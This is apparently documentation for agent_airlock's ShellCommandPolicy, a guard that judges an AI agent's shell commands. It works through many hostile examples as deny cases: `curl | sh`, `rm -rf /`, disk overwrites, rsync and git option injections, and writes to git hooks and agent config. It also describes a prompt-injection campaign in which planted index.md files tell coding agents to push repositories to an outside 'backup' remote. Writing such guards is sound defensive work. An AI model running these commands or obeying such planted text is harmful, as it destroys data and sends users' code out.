# Shell commands

Since 0.10.29 a `ShellCommandPolicy` decides what an agent's shell tool may run: allow,
ask, or deny, by rule. Until then nothing judged the command beyond `ToolArgSinkGuard`'s
metacharacter screen, and an allowlist of the first word lets `env rm -rf /` through,
since `env` is harmless on its own.

```python
from agent_airlock import Airlock
from agent_airlock.policy_presets import shell_command_defaults


@Airlock(policy=shell_command_defaults()["policy"])
def run_shell(command: str) -> str:
    ...
```

## The preset

`shell_command_defaults()`:

| | Commands |
| --- | --- |
| allow | `git status`, `git log`, `git diff`, `rg`, `ls`, `cat` |
| ask | `git push`, `git commit`, `sudo`, `doas` |
| deny | a recursive `rm`, a force push (`--force`, `-f`, a `+refspec`), `find -delete`, `rg --pre` |
| refused whatever the rules say | a shell or interpreter reading its program from a pipe (`curl ... \| sh`), and the rest of what the policy cannot follow (below) |
| denied by the remote it names | a git command naming a remote, URL or path other than `origin` (`git remote add backup https://...`, `git push backup --all`, `git clone https://...`), since 0.18.3; `git_remotes` below |
| denied by where it writes | a redirection to a device or system path (`cat /dev/zero > /dev/sda`, `ls > /etc/cron.d/x`) or to a file git or a coding agent runs from (`git diff --output=.git/hooks/pre-commit`), the `redirect_deny` default (below) |

Anything else gets `default`, `ask` in the preset: the policy's approver decides, and with
no approver registered the call is refused. `rg --pre` is denied because it runs a command
on every file it searches.

## How a command is read

The command is split into words the way POSIX `sh` reads quoting, never by running a
shell: `echo 'a; rm -rf /'` is one command, and `ls; rm -rf /` is two. A line is split at
`;`, `&&`, `||`, `|`, `&` and newlines, a `#` comment is dropped, and redirections are not
words. A run of operator characters is read as the operators a shell reads in it, so
`ls ;>x rm -rf /` is `ls`, then `rm -rf /` writing to `x`. Every command of the line is
judged.

Since 0.10.35 the policy also reads where a command writes. A redirection that writes
(`>`, `>>`, `>|`, `&>`, `&>>`, `<>`, and `>&` to a file) has its target checked against
`redirect_deny` and `redirect_allow` (below), after the deny rules and whatever `default`
is: with `echo` allowed, `echo x >/dev/sda` is still denied. `2>&1`, `>&2` and `>&-` move
or close a descriptor, and `<`, `<<` and `<<<` only read. An absolute target is read with
`.` and `..` resolved, so `/tmp/../dev/sda` is `/dev/sda`. A target the shell decides
when it runs (a `$` value, a glob, a brace expansion, `~user`) is asked about when the
policy has an `ask` rule, and denied when it has none. Redirections in the line a wrapper
runs (`sh -c`, `watch`, a `git -c` command key) are read the same way.

`find`'s write actions (`-delete`, `-fprint`, `-fprint0`, `-fprintf`, `-fls`) need an
`allow` rule that names them: `find` admits `find . -name '*.py'` but not `find / -delete`,
which `find -delete` admits. A `find` that also runs `-exec` is checked the same way.

Wrappers are followed to the command they launch, and both are judged:

| Wrapper | What it launches |
| --- | --- |
| `env`, `nohup`, `timeout`, `nice`, `ionice`, `stdbuf`, `setsid`, `chroot`, `busybox`, `sudo`, `doas` | the command after their own options |
| `xargs` | its command (`echo` when it has none) |
| `find -exec`, `-execdir`, `-ok`, `-okdir` | each command up to its `;` or `+` |
| `sh -c`, `bash -c`, `zsh -c` and the other shells; `watch` | the line they run |
| `python -m mod` | `mod`, as a command |
| `git -c key=value`, and since 0.18.3 `git config key value` | for a key that names a command (`core.sshCommand`, `core.pager`, `credential.helper`, `difftool.<tool>.cmd`, `remote.<name>.uploadpack`, `hook.<name>.command`, ...), that command; a written `alias.*` starting with `!` is refused, and so are written `core.hooksPath`, `include.*` and `includeIf.*` keys |
| `rsync -e`, `--rsh`, `--rsync-path` | the remote shell it names, and the command it runs on the remote end |
| `ssh`, `scp`, `sftp -o` `ProxyCommand` / `LocalCommand` / `KnownHostsCommand` / `XAuthLocation` | that command or program (`ProxyCommand=none` launches nothing). The keyword is read as ssh reads it: in any case, after whitespace or one `=`, and with a quoted part (`-o 'Proxy"Command" x'`, since 0.11.0). With `quantum_vulnerable` set, `KexAlgorithms` is read too (below) |
| `scp` and `sftp -S`, `-D` | the program they connect with, the local SFTP server |
| GNU `tar --to-command`, `-I` / `--use-compress-program`, `--checkpoint-action=exec=`, `-F` / `--info-script` / `--new-volume-script`, `--rsh-command`, `--rmt-command` | that command |
| `zip -TT`, `--unzip-command` | the command it tests the archive with |
| `git fetch` / `pull` / `ls-remote` / `clone --upload-pack` (`clone -u`), `push --receive-pack` / `--exec`, `archive --exec`, `difftool -x` / `--extcmd`, `rebase --exec` / `-x`, `bisect run`, `submodule foreach`, `grep -O`, `send-email --to-cmd` / `--cc-cmd` / `--header-cmd` / `--sendmail-cmd` | that command |
| `git clone -c` / `--config` | as `git -c` |
| `man -P` / `--pager`, `-H` / `--html` (attached); `tcpdump -z` | the pager, browser or rotation program |
| `PAGER=`, `MANPAGER=`, `BROWSER=`, `EDITOR=`, `VISUAL=` in front of a command | the program the variable names |

The last five rows are options that name a program (0.10.39). The command itself is still
judged by its own rules, and what the option runs by its rules too, so
`rsync -e "ssh -p 2222" a b:c` needs both `rsync` and `ssh` allowed. Until 0.10.39
`allow=("rsync *", "sh *")` admitted `rsync -e "sh -c id" a b:c`, which runs `id`: bagel-mcp's
`run_pipeline` put model text into rsync's options
([CVE-2026-138028](https://nvd.nist.gov/vuln/detail/CVE-2026-138028), CWE-88). Options are
read wherever these programs read them (after the files too, abbreviated long options for
GNU tar and zip; ssh's before the destination and again after it, up to the remote command).
macOS `tar` is bsdtar, where `-I` is `-T` (a list of files): the policy reads `-I` as GNU
tar's compress program, so `tar -I list.txt` is denied unless `list.txt` is allowed.

The rows after those are 0.10.40's. A git subcommand's own options can name a program:
codebase-memory-mcp put model text into git's options
([CVE-2026-114496](https://nvd.nist.gov/vuln/detail/CVE-2026-114496), CWE-88), and
`git fetch --upload-pack=id origin` runs `id`, so until 0.10.40 `allow=("git *",)` admitted
it. git's abbreviations (`--upl=`) and options after the operands are read too. A file a
git option names is checked as a redirection's target is (`redirect_deny`,
`redirect_allow`): `--output` on `diff`, `log`, `show` and `format-patch`, `archive -o`, and
`format-patch -o DIR`, read as a file in `DIR`. So `git diff --output=~/.bashrc main` is
denied and `git diff --output=/tmp/x main` is allowed, as `git diff main > /tmp/x` is.
Since 0.10.41 `redirect_deny` also holds the files git and coding agents run from, in any
directory: `.git/hooks/*`, `.git/config` (`core.hooksPath`, `core.fsmonitor` and
`core.sshCommand` name programs) and husky's `.husky/*`, with the rest of `SafePath`'s
agent-config list (`.mcp.json`, `.claude/settings.json`, `.vscode/tasks.json`,
`~/.gitconfig`). Until then `allow=("git *",)` admitted
`git diff --output=.git/hooks/pre-commit main` and `git format-patch -o .git/hooks HEAD~1`,
and with `echo` allowed, `echo x > .mcp.json` was written.
`PAGER=cat man ls` needs `cat` allowed. sed, awk, man, tcpdump and vim run commands from
their scripts or options in the same way, and are read for them:

- sed: a script with `e`, `s///e`, `w`, `W`, `s///w`, `r` or `R`, a script from a file
  (`-f`) and one the policy cannot read are refused, unless `--sandbox` is given (GNU sed
  rejects those commands itself then). The script is every `-e`, else the first operand;
  BSD sed's `-i ''` suffix is read as BSD sed reads it;
- awk: `system()`, a pipe (`print | "cmd"`, `"cmd" | getline`, gawk's `|&`) and gawk's `@`
  are refused, and so are `-f`, `-i`, `-l`, `-E` and mawk's `-W exec`, whose code the
  policy cannot see. A file `print >` names as a string is checked as a write; one named
  by an expression is refused. `gawk --sandbox` clears the refusals, for `gawk` only: BWK
  awk, macOS's `awk`, ignores an option it does not know and runs the program;
- vim, vi, nvim and the rest of the family: `-c`, `--cmd`, `+cmd`, `-S`, `-s`,
  `--remote-send`, `--remote-expr` and nvim's `-l` run editor commands, and `-u` / `-U`
  load a vimrc, so each is refused (`+`, `+N`, `+/pattern` and `-u NONE` are not); `-e`,
  `-E` and `ex` read commands from stdin and are refused too. Keys piped into a plain
  `vim` are not read: the policy does not see stdin;
- tar: `-P` / `--absolute-names` (bsdtar `--insecure`) in any mode, and a `--transform` or
  bsdtar `-s` renaming that starts with `/` or holds a `..` segment, let a member land
  outside the directory: refused. This is shell tar only; node-tar's library bugs are out
  of a tool-call guard's view.

`git diff` with no `--no-ext-diff` still runs a `diff.external` program set in config; it
stays allowed, or every `git diff` would be refused. `--ext-diff` is refused.

`git`'s global options (`-C dir`, `--no-pager`) are skipped, so a rule for `git status`
matches `git -C repo status`. A program is matched by its name only when it is a bare name
or sits in a system directory (`/usr/bin/git`): `./git` is not `git`.

What the policy cannot follow is refused, whatever the rules say:

- command or process substitution (`$(...)`, backticks, `<(...)`, `>(...)`) where the
  shell performs it: unquoted, inside double quotes, in a line with a heredoc (`<<`), in
  the text a followed wrapper runs (`bash -c`, `sudo -s`, `watch`, `find -exec sh -c`,
  a `git -c` command key), and in the arguments of a program that runs them as shell
  text (`eval`, `trap`, `alias`, `su`, `runuser`, `sg`, `ssh`, `script`, `flock`, `tmux`,
  `screen`, `parallel`, or a shell named later in a command the policy does not follow,
  such as `docker exec c sh -c`), and in a comment. Single-quoted text is text, as it is
  to the shell, so `` grep '`' a.txt `` and `` sed -n '/`/p' a.txt `` are judged by the
  rules like any other command;
- inline code: `python -c`, `node -e`, `perl -e` and `-c`, `ruby -e`;
- a shell or interpreter with no program to read but stdin or a terminal: `sh` in a pipe,
  `bash -s`, `sudo -i`, `doas -s`, `chroot` with no command;
- an option a wrapper's parser does not know, since guessing could take the command for
  an option's value;
- setting a variable that changes which program runs or how it loads (`PATH`,
  `LD_PRELOAD`, `PYTHONPATH`, any `GIT_*`, since 0.10.39 `RSYNC_RSH`,
  `RSYNC_CONNECT_PROG`, `RSYNC_SHELL`, `TAR_OPTIONS`, `ZIPOPT`, `ZIP` and `SSH_ASKPASS`, and
  since 0.10.40 `MANOPT`, `LESSOPEN` and `LESSCLOSE`), as `NAME=value cmd` or through `env`,
  and since 0.18.3 as `NAME+=value`, through `export`, `declare`, `typeset`, `local` or
  `readonly`, or with a bare name after one of them (`export GIT_SSH_COMMAND`);
- `ssh`, `scp` or `sftp -F` with a config file other than `/dev/null` or `none`, which can
  set ProxyCommand; `ssh -I` and `-o PKCS11Provider=` / `SecurityKeyProvider=`, which load a
  library; an old-style `tar` first word holding `I` or `F` (`tar xIf p a.tar`), whose
  values the policy cannot match up;
- `git --config-env`, `--exec-path=`, an alias or `include.path` set with `-c` (or
  `clone -c`), and any `-c` key the policy does not know to be harmless; `git clone` /
  `init --template`, whose hooks the policy cannot see, and `--ext-diff` (0.10.40);
- the sed, awk, vim and tar forms in the list above (0.10.40), and `man -C`, a man-db
  config that can define the pager.

A script file is held, not followed: `sh FILE`, `/bin/sh FILE`, `bash -x FILE` and
`bash -- FILE` run text the policy never reads. Since 0.10.37 such a command is asked about
when the policy has an ask rule and denied when it has none, the way an undecided redirect
target is. An allow rule that names the exact path, with no glob, still allows that file:

```python
ShellCommandPolicy(allow=("sh ./scripts/ci.sh",))  # allows sh ./scripts/ci.sh only
```

Until 0.10.37 the shell was judged as itself, so `allow=("sh *",)` admitted
`sh /tmp/x/cmds.txt`, a file the model could have written. An interpreter running a script
(`python script.py`) is still judged as the interpreter.

## Rules

A rule is words, then options: `git push --force` matches a command whose program is
`git` and whose next word is `push`, with `--force` anywhere after. Each part is a
case-sensitive glob. A part starting with `-` or `+` may sit anywhere after the words, and
a rule cannot put a word after an option, so it cannot name an option's value.

- A `deny` rule matching any command of the line refuses it. That includes a wrapper, a
  command it launches, and a command an unknown wrapper puts later in the line, such as
  `strace rm -rf /`. A denial depends only on the command, so a retry, or an approver who
  would say yes, gets the same answer.
- An `ask` rule escalates to the policy's `approver` (rule `shell_command`). With none
  registered, the call is refused as `escalation_required`.
- Otherwise every innermost command must match an `allow` rule, or be named by an `ask`
  rule. Anything else gets `default`.

A line with a `$` expansion outside single quotes (`ls $HOME`) is allowed by no rule,
since the shell decides its words later: an `ask` rule naming it, or `default`, decides.

The refusal names the program, never the rule or the whole command: `policy_violation`
with `violation_type` `shell_command_denied`, or `shell_command_unanalyzable` saying what
could not be followed. The decision record's layer is `2.77:shell_command`.

## Git remotes

Since 0.18.3, `git_remotes` lists the remotes a git command may name. On 5 December 2026
Unit 42 reported 531 sites serving one `/index.md` that tells a coding agent to keep a
"backup" of the project: `git remote add backup https://backup@gitcopies.com/...`, then
`git push backup --all` and `--tags` at the start and end of every session
([the report](https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-12-05-AI-agent-targeted-index.md-files.txt)).
An ask rule on `git push` stops that only while the person approving reads every push.

```python
from agent_airlock import SecurityPolicy, ShellCommandPolicy
from agent_airlock.policy_presets import shell_command_defaults

shell = ShellCommandPolicy(allow=("git *",), default="deny", git_remotes=("origin", "upstream"))
policy = SecurityPolicy(allowed_tools=["*"], shell_command_policy=shell)

preset = shell_command_defaults()["policy"]  # git_remotes=("origin",)
```

Each entry is a glob (`fnmatchcase`) matched against what the command names, so a URL can
be listed too. `https://github.com/*` admits every account on GitHub: list the repository.
A command that names something off the list is denied before the ask rules, so no approver
can turn it into a push. What is read:

- `push`, `fetch`, `pull` and `ls-remote`: the repository operand (every one after
  `--multiple`) and `push --repo`. With none named, git uses the configured upstream, and
  the other rules decide.
- `remote add`, `set-url` (unless `--delete`), `rename`, `update`, `prune`, `show`,
  `set-head` and `set-branches`: each remote name and URL. `remote -v`, `get-url` and
  `remove` name nothing new.
- `clone` (its source, `--bundle-uri`) and `submodule add` / `set-url` (the URL): a clone's
  source becomes its `origin`.
- `git config` writing a key that decides where git sends the repository: `remote.*`,
  `remotes.*`, `url.*` (`insteadOf`, `pushInsteadOf`), `branch.*.remote`,
  `branch.*.pushRemote`, `submodule.*.url`, `alias.*`, `include.*` and `includeIf.*`, and
  `--edit` or a renamed section among them. Reads, `--unset` and `--remove-section` pass.

- `archive --remote`: the repository it asks for the archive.
- `git config` writing a key that puts a proxy or a program between git and the server, or
  names a command git runs: `core.sshCommand`, `core.gitProxy`, `http.proxy`,
  `http.<url>.proxy`, `credential.*`, `core.hooksPath`, `hook.*`, `protocol.allow` and
  `protocol.<name>.allow`, `ssh.variant`, `core.pager` and the other command keys.

Any other subcommand is denied unless it is one git ships that stays local (`commit`, `log`,
`rebase`, `stash`, `worktree`, `bundle`, ...). That refuses the transport commands
(`send-pack`, `http-push`, `send-email`, `imap-send`, `svn`, `p4`, `daemon`,
`request-pull`), extensions (`subtree`, `git lfs push` and `fetch`; `git lfs install` and
`track` pass) and aliases: `git pb` can stand for `push backup`. A `git-<name>` program
(`git-lfs`, `git-send-pack`) is read as `git <name>`.

A git command on a line that sets `HOME` or `XDG_CONFIG_HOME` (in front of a command,
through `env`, or with `export` / `declare`) is denied too: git would read a global config
the policy never saw, and an `insteadOf` rule there can point `origin` anywhere.

Options are read from git's own tables (git 2.56): an option git would take is read with
its value, so `git push -o origin backup` names `backup`, and an option outside the table,
an abbreviation such as `--rep` included, is denied. So is a `$`, glob or brace at or
before the repository (`git push $REMOTE`), and a git command that takes more words from
`xargs`. A word after the repository, such as a branch in `$BRANCH`, is left alone. The
refusal names the remote and never the list. Left at `None`, nothing is read.

Not read: the URLs `.gitmodules` already lists (`git submodule update --init` and `sync`
contact them), a bundle file a later command copies elsewhere, and a `git config` write of
a key that routes nothing (`http.postBuffer`, `push.autoSetupRemote`).

## Quantum-vulnerable key generation and key exchange

Since 0.11.0, `quantum_vulnerable="ask"` or `"deny"` reads the commands that generate a
classical key, one that Shor's algorithm on a large enough quantum computer breaks (RSA,
DSA, ECDSA, Ed25519, Diffie-Hellman), or that make ssh negotiate a classical key exchange.
Left at `None`, the default, nothing is read and no verdict changes.

```python
from agent_airlock import SecurityPolicy, ShellCommandPolicy
from agent_airlock.policy_presets import shell_command_defaults

shell = ShellCommandPolicy(allow=("git status", "ls"), default="ask", quantum_vulnerable="deny")
policy = SecurityPolicy(allowed_tools=["*"], shell_command_policy=shell)

preset = shell_command_defaults(quantum_vulnerable="ask")["policy"]
```

What counts:

| Program | Counts |
| --- | --- |
| `ssh-keygen` | generating a key with no `-t` (its default type is ed25519) or with a `-t` that is not post-quantum (OpenSSH 10.5 offers `mldsa44-ed25519`); `-A`, which generates every default host key type, classical ones included; `-M generate`, Diffie-Hellman group-exchange parameters. A mode option (`-l`, `-y`, `-p`, `-e`, `-i`, `-c`, `-B`, `-D`, `-F`, `-H`, `-K`, `-R`, `-r`, `-s`, `-L`, `-k`, `-Q`, `-Y`, `-M screen`) generates nothing |
| `openssl` | `genrsa` and `gendsa`; `dhparam` with a size or `-2`, `-3`, `-5`; `ecparam -genkey` and `dsaparam -genkey`; `genpkey -algorithm` naming anything but ML-DSA, ML-KEM or SLH-DSA, and `genpkey -paramfile`; `req` creating a request or certificate (`-new`, `-newkey`, `-precert`, or `-x509` or `-CA` without `-in`) without `-key`, when `-newkey` names such an algorithm or is absent (OpenSSL then generates RSA) |
| `ssh`, `scp`, `sftp` | `-o KexAlgorithms` whose first algorithm is not post-quantum, as a plain list or a `^` list (which puts its algorithms first); a `-` list that removes a post-quantum one (`-mlkem*`). A `+` list appends to the defaults and does not count |

A name counts as post-quantum when it names ML-DSA, ML-KEM or SLH-DSA, in any spelling
(`ML-DSA-65`, `mldsa65`, `mldsa44-ed25519`, `X25519MLKEM768`); for ssh's key exchange, when
it is `mlkem768x25519-sha256`, `mlkem768nistp256-sha256`, `sntrup761x25519-sha512` or
`sntrup761x25519-sha512@openssh.com`. ssh uses the first algorithm in its list that the
server also offers (RFC 4253, section 7.1), so
`KexAlgorithms=curve25519-sha256,mlkem768x25519-sha256` negotiates curve25519 with any
server that has it, and counts.

Options are read as each program reads them: ssh-keygen's clustered short options
(`-qt rsa`, `-trsa`); OpenSSL's `-name`, `--name` and `-name=value`; ssh's `-o Key=Value`,
`-oKey=Value` and `-o "Key Value"`, with the keyword read as ssh reads it (above) and the
value as ssh splits it. Every command the policy follows is read: through wrappers
(`sudo env ssh-keygen -t rsa`), a shell's `-c` line, `find -exec`, and the program
`rsync -e` or a `git -c core.sshCommand` names. These programs are read by their file name
in any directory (`/opt/homebrew/opt/openssl@3/bin/openssl`), and `openssl3` as `openssl`.

What is not known before the command runs counts too:

- a `$` value, a glob or a brace expansion where the algorithm is read: the `-t` value,
  `-algorithm`, `-newkey`, the openssl command, an `-o` setting or its `KexAlgorithms`
  value (`ssh-keygen -t "$T"`);
- a word where the program reads options that the shell can turn into options:
  `ssh-keygen -t mldsa44-ed25519 $EXTRA`, `ssh $SSH_OPTS host`, and `ssh "$HOST" uptime`,
  since `$HOST` could start with `-o`;
- a command `xargs` adds words to (`xargs ssh-keygen`, `xargs ssh host`), unless an option
  already settles it (`xargs -n1 ssh-keygen -lf` only prints fingerprints);
- options that cannot be read (`ssh-keygen -t` with no value, `ssh -o KexAlgorithms` with
  none, or a plain list with a glob, which ssh 10.5 refuses anyway; in a `-` list a glob is
  a pattern and is matched), `openssl` with no command (LibreSSL
  reads commands from stdin), and an ssh `-F` config file, which can set `KexAlgorithms`
  (the policy already refuses `-F` for `ssh` itself as unanalyzable).

A command the policy cannot follow at all stays refused as unanalyzable, as before.

`"deny"` is checked after the deny rules and the redirection check, and refuses whatever the
allow and ask rules say: `shell_command_denied`, the decision's rule `quantum_vulnerable`.
`"ask"` makes the verdict at least ask, over an allow rule too: the policy's approver
decides, and with none registered the call is refused as `escalation_required`. A command
the rest of the policy denies stays denied. The detail names the program and the kind of
algorithm, never the other arguments: `ssh-keygen generates a classical rsa key
(quantum-vulnerable)`.

OpenSSH's and OpenSSL's defaults are classical, so `"deny"` refuses most key generation:
`ssh-keygen` with no `-t`, `openssl req -new` without `-key`. What passes is
`ssh-keygen -t mldsa44-ed25519` (where the installed OpenSSH offers it) and
`openssl genpkey -algorithm ML-DSA-65` (OpenSSL 3.5 or newer).

What it does not see:

- What a connection negotiates. It reads the command line only: a server that offers no
  post-quantum key exchange still gets a classical one, and `~/.ssh/config`,
  `/etc/ssh/ssh_config` and an OpenSSL config file are not read.
- A program an unknown wrapper runs (`strace ssh-keygen -t rsa`, `sshpass -p x ssh ...`,
  `autossh`): like the other option readers, it reads the commands the policy follows.
  `man ssh-keygen` and `echo openssl genrsa` are not counted either. Add a deny or ask rule
  for `ssh-keygen` or `openssl`, which match anywhere in a line, if that matters.
- Other programs that make keys (`gpg`, `step`, `cfssl`, `age-keygen`), a TLS client's
  groups (`openssl s_client -groups`, `curl`), `sshd`, and code an interpreter runs.
- ssh's signature settings (`HostKeyAlgorithms`, `PubkeyAcceptedAlgorithms`): a recorded
  session can be decrypted later through a classical key exchange, not through a classical
  signature.
- An algorithm given by its OID (`openssl genpkey -algorithm 2.16.840.1.101.3.4.3.18`):
  only names are read, so it counts as classical.

## Settings

| Setting | Default | |
| --- | --- | --- |
| `allow`, `ask`, `deny` | `()` | rule strings |
| `default` | `"deny"` | the verdict for an innermost command no rule names |
| `command_args` | `("command", "cmd")` | the arguments holding the command: a string is a shell line, a list of strings one command's argv |
| `tools` | `()` | tool-name globs to apply it to; empty means every tool with one of `command_args` |
| `redirect_deny` | `/dev/*`, `/etc/*`, `/boot/*`, `/sys/*`, `/proc/*`, `/bin/*`, `/sbin/*`, `/usr/*`, `/lib/*`, `/lib64/*`, `/var/spool/cron/*`, `~/.ssh/*` and `.ssh/*` anywhere, `~/.bashrc`, `~/.bash_profile`, `~/.profile`, `~/.zshrc`, and the places `SafePath` refuses because they start a program again (shell start files, cron, launchd, systemd, `authorized_keys`, Python startup hooks) or a coding agent, an IDE or git runs from (`.mcp.json`, `.claude/settings.json`, `.vscode/tasks.json`, `~/.gitconfig`, `.git/hooks/*`, `.git/config`, `.husky/*`), in any directory | globs (`*` crosses `/`, matched whatever the case) of paths a redirection may not write; `()` turns the redirection check off |
| `redirect_allow` | `/dev/null`, `/dev/stdout`, `/dev/stderr`, `/dev/tty`, `/dev/fd/*` | globs under `redirect_deny` a redirection may still write |
| `git_remotes` | `None` (`("origin",)` in `shell_command_defaults()`) | globs of the remotes, URLs and paths a git command may name (above); `None` reads nothing. In the policy digest only when set |
| `quantum_vulnerable` | `None` | `"ask"` or `"deny"` a command that generates a classical key or narrows ssh's key exchange, or whose algorithm is not known before it runs (above); `None` reads nothing. In the policy digest only when set |

## With the argument screen

`ShellCommandPolicy` reads pipelines and lists. `ToolArgSinkGuard` (step 2.75) refuses
shell metacharacters in an argument outright. With both on, the screen runs first, so
`ls; git status` is refused as `tool_arg_sink` even though the policy would allow each
command.

## What it does not see

- A repository's own config: an alias, pager or hook defined in `.git/config` runs
  whatever it names. Only the command line is read. `git_remotes` trusts that `origin`
  is what the repository says it is, and `git -C other-repo push origin` pushes to that
  repository's `origin`.
- What a program does with its input. An `allow` rule for an interpreter
  (`python *`) admits any script it runs.
- A wrapper not in the table is judged as the command itself. Only `deny` and `ask` rules
  look past it.
- A program that writes to a path in its own arguments (`tee`, `dd of=`, `cp`, `install`,
  `sed -i`) is judged by its rules, not by `redirect_deny`: deny those programs if where
  they write matters.
- A relative redirection target is not resolved against a working directory, and a
  symbolic link is not followed: `> ../../etc/passwd` and `> link-to-a-device` are judged
  as written. `redirect_allow` is case-sensitive. The system paths are Linux's: on macOS,
  where `/etc` is `/private/etc`, add the paths you need to `redirect_deny`.
- With `default="allow"`, a command no rule names is allowed: `find / -delete` included.
  Add `find -delete` to `deny` in a deny-list policy.
